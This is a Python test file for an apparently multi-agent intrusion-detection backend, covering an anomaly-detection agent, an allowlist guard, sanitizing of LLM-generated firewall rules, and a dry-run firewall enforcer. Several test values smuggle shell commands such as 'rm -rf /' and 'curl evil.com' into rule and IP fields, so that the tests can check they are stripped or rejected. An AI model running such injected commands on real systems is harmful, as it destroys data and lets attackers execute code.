"""
Unit and integration tests for v2 Agents 6, 7, 8 and Phase 4 guardrails.
"""
import numpy as np
from backend.app.config import FLOW_FEATURES, DATA_DIR
from backend.app.agents.autoencoder_agent import ZeroDayDriftAgent
from backend.app.engine.replay_orchestrator import ReplayOrchestrator


def test_agent6_autoencoder_and_causal_psi():
    a6 = ZeroDayDriftAgent()
    assert a6.backend_name in ("pytorch_cpu", "onnxruntime")

    # Realistic benign median baseline vs extreme synthetic zero-day perturbation
    benign_vec = np.expm1(np.maximum(a6.scaler.center_, 0.0)).astype(np.float32)
    X = np.tile(benign_vec, (25, 1))
    X[24, :] = 1e6  # Extreme multi-feature anomaly on last flow

    res = a6.evaluate_batch(X)
    assert len(res) == 25
    assert 0.0 <= res[0].reconstruction_score <= 1.0
    assert res[24].reconstruction_error > res[0].reconstruction_error
    assert res[24].reconstruction_score > res[0].reconstruction_score
    assert res[24].is_zero_day_candidate is True
    # Causal PSI: flows 0..18 have <20 samples so psi=0.0, flow >=19 computes PSI strictly from 0..i
    assert res[0].drift_psi == 0.0
    assert res[24].drift_psi >= 0.0


def test_orchestrator_populates_agent6():
    orch = ReplayOrchestrator()
    summary = orch.run_replay()
    assert summary["total_records"] == 200
    assert orch.replay_items[0].agent6 is not None
    assert orch.replay_items[0].agent7 is not None
    assert orch.replay_items[199].agent6 is not None
    assert orch.replay_items[199].agent7 is not None


def test_agent7_blast_radius_guard():
    from backend.app.agents.asset_guard_agent import AssetGuardAgent
    from backend.app.config import update_agent_config, reset_agent_config

    guard = AssetGuardAgent()
    try:
        # In competition mode: logs advisory without altering BLOCK
        update_agent_config({"system_mode": "competition"})
        r_comp = guard.evaluate_guard("8.8.8.8", "192.168.10.50", 22, proposed_action="BLOCK")
        assert r_comp.src_is_allowlisted is True
        assert r_comp.dst_asset_tier == "CRITICAL_AUTH_SERVER"
        assert r_comp.recommended_action == "BLOCK"
        assert r_comp.blast_radius_downgraded is False

        # In production mode: downgrades allowlisted DNS/loopback to prevent self-inflicted DoS
        update_agent_config({"system_mode": "production", "enable_allowlist_guard": True})
        r_dns = guard.evaluate_guard("8.8.8.8", "192.168.10.50", 22, proposed_action="BLOCK")
        assert r_dns.recommended_action == "RATE_LIMIT"
        assert r_dns.blast_radius_downgraded is True

        r_loop = guard.evaluate_guard("127.0.0.1", "10.0.0.5", 5432, proposed_action="BLOCK")
        assert r_loop.dst_asset_tier == "DATABASE_TIER"
        assert r_loop.recommended_action == "ALERT_ONLY"
        assert r_loop.blast_radius_downgraded is True
    finally:
        reset_agent_config()


def test_agent8_copilot_validation_and_causal_api():
    from fastapi.testclient import TestClient
    from backend.app.agents.copilot_agent import CyberSentinelLlamaCopilot
    from backend.app.models.schemas import CopilotIncidentResponse, ReplayFlowItem, Agent3Result
    from backend.app.main import app

    copilot = CyberSentinelLlamaCopilot()

    # Adversarial simulated LLM output with shell injection & allowlisted IP must be sanitized
    fake_item = ReplayFlowItem(
        record_id="F000010",
        seq=10,
        day="2026-10-31",
        time_offset="00:10.0",
        source_ip="8.8.8.8",
        destination_ip="192.168.10.50",
        source_port=5353,
        destination_port=22,
        protocol=6,
        action="ALLOW",
        applied_policy_id="",
        features={},
        agent3=Agent3Result(final_class="BRUTE_FORCE", evidence_status="AGREED", rationale="test", latency_ms=0.1),
    )
    malicious_llm_out = CopilotIncidentResponse(
        arbitrated_verdict="BRUTE_FORCE",
        confidence_level="HIGH",
        mitre_tactic="Credential Access",
        mitre_technique_id="T1110.001",
        severity="HIGH",
        recommended_action="BLOCK",
        recommended_scope="SOURCE_IP",
        recommended_ttl_flows=50,
        root_cause_summary="test",
        firewall_rule_nft="nft add element; rm -rf /",
        suricata_rule="bad_rule && curl evil.com",
    )
    sanitized = copilot._validate_and_sanitize_response(malicious_llm_out, fake_item)
    assert ";" not in sanitized.firewall_rule_nft
    assert "rm -rf" not in sanitized.firewall_rule_nft
    assert "&&" not in sanitized.suricata_rule
    assert sanitized.suricata_rule.startswith("alert ")

    # API & WebSocket causal enforcement test
    with TestClient(app) as client:
        res = client.post("/api/copilot/analyze", json={"record_id": "F000005", "max_seq": 5})
        assert res.status_code == 200
        data = res.json()
        assert data["seq"] == 5
        assert data["incident"]["rule_validated"] is True

        # Future record beyond max_seq must be rejected (strict causality)
        future = client.post("/api/copilot/analyze", json={"record_id": "F000020", "max_seq": 5})
        assert future.status_code == 404

        with client.websocket_connect("/ws/copilot") as ws:
            ws.send_json({"command": "ask", "record_id": "F000005", "max_seq": 5, "question": "Give me the MITRE mapping"})
            reply = ws.receive_json()
            assert reply["type"] == "COPILOT_REPLY"
            assert reply["causal_horizon_seq"] == 5


def test_phase4_live_ingress_and_safe_firewall_dry_run():
    import pytest
    from fastapi.testclient import TestClient
    from backend.app.engine.live_ingress import FirewallEnforcer
    from backend.app.main import app

    enforcer = FirewallEnforcer(enforce=False)

    # Allowlisted IP must never produce a block execution
    allow_res = enforcer.apply_ip_rule("8.8.8.8", action="BLOCK")
    assert allow_res["action"] == "SKIPPED_ALLOWLISTED"
    assert allow_res["executed"] is False

    # Valid attacker IP produces validated shell=False argv in dry-run mode
    atk_res = enforcer.apply_ip_rule("172.16.0.1", action="BLOCK", timeout_seconds=300)
    assert atk_res["dry_run"] is True
    assert atk_res["argv"][:5] == ["nft", "add", "element", "inet", "filter"]

    # Shell injection attempt fails IP/CIDR validation
    with pytest.raises(ValueError):
        enforcer.apply_ip_rule("172.16.0.1; rm -rf /", action="BLOCK")

    with TestClient(app) as client:
        st = client.get("/api/firewall/status")
        assert st.status_code == 200
        assert "ingress" in st.json()

        dr = client.post("/api/firewall/dry-run?target=172.16.0.1&action=BLOCK&timeout_seconds=120")
        assert dr.status_code == 200
        assert dr.json()["dry_run"] is True
